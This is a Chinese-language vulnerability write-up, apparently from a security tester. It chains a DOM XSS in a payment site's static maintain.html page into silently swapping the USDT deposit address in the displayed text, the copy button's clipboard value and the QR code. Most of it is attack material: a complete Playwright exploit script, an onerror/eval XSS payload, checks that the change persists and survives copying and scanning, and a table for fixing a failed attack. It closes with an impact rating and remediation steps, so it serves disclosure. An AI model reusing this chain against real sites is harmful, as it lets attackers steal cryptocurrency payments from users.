# SPA 充值收款面客户端劫持（同源 DOM 注入 → 地址/剪贴板/二维码三路改写）

本条目是入口条目的**下游利用证明**：入口只证明「同源任意 JS 执行」，
这一条证明该 JS 能把真实充值弹窗的收款面完整、静默、持久地换成验证者地址。

- 入口：`/assets/maintain.html#<urlencoded JSON>` 直写 innerHTML（同源，静态文件，一条链接可信度高）
- 目标面：SPA 充值流程 `/admin/banking-services/recharge` 的 `app-usdt` 收款弹窗
- 结论：文本、复制、扫码三条路径全部可控，SPA 自检不告警，1~6s 不回滚

---

## 0. 目标侧真实 DOM（实测基线）

```
modal_baseline = {
  addr: "TD395…cSQGq",        // 文本节点「钱包地址：<ADDR>」
  clip: "TD395…cSQGq",        // .copy-btn[data-clipboard-text]
  qr_head: "data:image/png;base64,iVBORw0K",
  alert: false
}
qr_baseline_decode = { text: "TD395…cSQGq", match_real: true }
```

三处同源可控，且二维码是前端渲染的 dataURL（不是服务端图片，无签名保护）。

## 1. 静态佐证：为什么改属性就能改复制结果

`app-usdt` 弹窗内复制按钮由 **clipboard.js** 绑定，命中
`clipboard-*` 的 `getAttribute('data-clipboard-text')` 分支。
=> 只要改这个 DOM 属性，用户点「复制」拿到的就是新值，不需要碰任何 JS 逻辑。

## 2. 完整链路（PATH-B：iframe，推荐）

```
maintain.html#<hash injection>
  └─ inject iframe src="/home"                      → window.__QA = {"iframe":1}
     └─ frame: .quick-item.is-recharge.click()      → frame_url = /admin/banking-services/recharge
        └─ frame: click <button>申请汇款</button>    → app-usdt 渲染（记基线）
           └─ parent: 跨文档改写三处
              ├─ 地址文本节点.textContent = ATT
              ├─ .copy-btn.setAttribute('data-clipboard-text', ATT)
              └─ .qrcode-img img.src = ATT_QR(data:image/png;base64)
```

实测输出：

```
tamper            = {"ok":true,"real":"TD395…cSQGq","changed":1,"clip_after":"TWF5B…bFqgb","alert":false}
persist_1s/3s/6s  = {"clip":"TWF5B…bFqgb","addr_in_text":true,"alert":false}
qr_tampered_decode= {"text":"TWF5B…bFqgb","match_attacker":true}
copy_result       = {"clip_api":"TWF5B…bFqgb","btn_attr":"TWF5B…bFqgb","patched":"TWF5B…bFqgb","alert":false}
```

## 3. 等价路径（PATH-A：window.open + opener）

```
popup = window.open('/home')
opener_read = { has_doc: true, title: "DS" }         // 同源，可直接读子文档
... 同样三步改写 + 同样持久性/复制/扫码判据 ...
tamper_via_opener = {"ok":true,"changed":1,"clip_after":"TWF5B…bFqgb","alert":false}
```

两条路径都成立，说明不是某个 DOM 结构的偶然，而是「同源 + 无输出编码 + 无完整性校验」的通病。

## 4. 判据（必须三条同时成立）

| # | 判据 | 失败即不成立 |
|---|---|---|
| 1 | 改写后 1s/3s/6s 内无「安全警告」弹窗 | 出现告警 → 防篡改生效 |
| 2 | 地址文本 / data-clipboard-text 在 1~6s 内未被重渲染回真实值 | 被回滚 → SPA 有 re-render 覆盖 |
| 3 | 点复制后剪贴板 + 按钮属性 + 补丁捕获值三者均为 ATT；二维码离线解码 = ATT | 任一为服务端真值 |

## 5. 参考实现（Playwright 骨架）

```python
from playwright.sync_api import sync_playwright
ATT   = "TWF5B…bFqgb"          # 验证者占位 TRON 地址
ATTQR = "data:image/png;base64,..."   # 该地址二维码
INJ   = """/* 放到 maintain.html hash 的 title/desc 里 */
  var f=document.createElement('iframe'); f.id='qf'; f.src='/home';
  f.style.cssText='width:1200px;height:900px'; document.body.appendChild(f);
  window.__QA={iframe:1};
"""

with sync_playwright() as p:
    b  = p.chromium.launch(args=["--ignore-certificate-errors"])
    pg = b.new_page()
    pg.goto("https://<TARGET>/assets/maintain.html#" + urllib.parse.quote('{"title":"<img src=x onerror=eval(atob(S_PAYLOAD))>"}'))
    pg.wait_for_function("window.__QA")
    fr = pg.frame(url=lambda u: "/home" in u) or pg.frames[-1]
    fr.click(".quick-item.is-recharge")
    fr.wait_for_selector("text=申请汇款")
    fr.click("text=申请汇款")
    fr.wait_for_selector("app-usdt")
    base = fr.evaluate("""() => {
        const a=[...document.querySelectorAll('*')].find(e=>e.children.length===0 && /钱包地址/.test(e.textContent));
        return {addr:a.textContent, clip:document.querySelector('.copy-btn').getAttribute('data-clipboard-text'),
                qr:document.querySelector('.qrcode-img img').src.slice(0,22)};}""")
    # 跨文档改写（主文档对同源 iframe 有完整权限）
    pg.evaluate("""([att,qr])=>{const d=document.getElementById('qf').contentDocument;
        [...d.querySelectorAll('*')].forEach(e=>{if(e.children.length===0 && /钱包地址/.test(e.textContent))
            e.textContent=e.textContent.replace(/T[A-Za-z0-9]{20,}/,att);});
        d.querySelector('.copy-btn').setAttribute('data-clipboard-text',att);
        d.querySelector('.qrcode-img img').src=qr;}""", [ATT, ATTQR])
    for t in (1,3,6):
        pg.wait_for_timeout(1000)
        print(t, pg.evaluate("""att=>{const d=document.getElementById('qf').contentDocument;
            return {clip:d.querySelector('.copy-btn').getAttribute('data-clipboard-text'),
                    inText:d.body.innerText.includes(att)};}""", ATT))
    fr.click(".copy-btn")
    print(fr.evaluate("navigator.clipboard.readText()"))
```

二维码判据（离线，不联网）：

```python
import cv2, base64, numpy as np
buf = np.frombuffer(base64.b64decode(img_src.split(",",1)[1]), np.uint8)
print(cv2.QRCodeDetector().detectAndDecode(cv2.imdecode(buf, cv2.IMREAD_COLOR))[0] == ATT)
```

## 6. 与「防篡改机制」结论的关系（别写矛盾）

同一目标另有一条阴性结论：wallet_key/sign 自检**只比对服务端 parsedData**、只弹窗不阻断，
且收款地址由服务端下发、订单提交只发 `gateway_code`+金额（客户端改 localStorage 无效）。
本条目不与之冲突：

- 那条说的是「**订单里的地址字段/服务端数据**改不动」——成立；
- 本条说的是「**用户看到的地址、复制的地址、扫码得到的地址**被改」——同样成立；
- 两者的交集正是「想改只能走同源 JS 执行」，本条就是把这条路径走完并量化了。

## 7. 失败排查

| 现象 | 原因 |
|---|---|
| iframe 内被踢到登录页 | 第三方域 iframe（Chrome 115+ 存储分区）→ 必须同源 iframe / window.open |
| 改写被覆盖回真实地址 | 弹窗尚未渲染完就写；等 `app-usdt` 出现 |
| 点复制仍是真值 | 只改文本未改 `data-clipboard-text` |
| 二维码解码不匹配 | 用的是真实地址二维码 / img.src 未真正替换（CSP img-src） |
| 访问 `popup.document` 抛异常 | 非同源（镜像域/白标子域），或 COOP 生效 |
| 页面 200 但无执行 | hash 未 URL 编码、或命中 CSP / SPA 200 fallback |

## 8. 影响与修复

- 影响：受害者被诱导打开目标域链接后，站内充值的地址/复制/扫码三路全部指向攻击者；
  属客户端收款面劫持（output encoding / 完整性缺失），High。
- 修复：① 修掉入口的 innerHTML（改 textContent / 统一 escapeHtml）；
  ② 收款字段渲染后在写入 DOM 前做签名校验，或在复制/扫码时回查服务端签名；
  ③ 对地址文本/属性/二维码统一走一个不可被外部脚本改写的封装；
  ④ 加 CSP `script-src 'self'`（禁 inline）和 COOP/XFO 兜底。
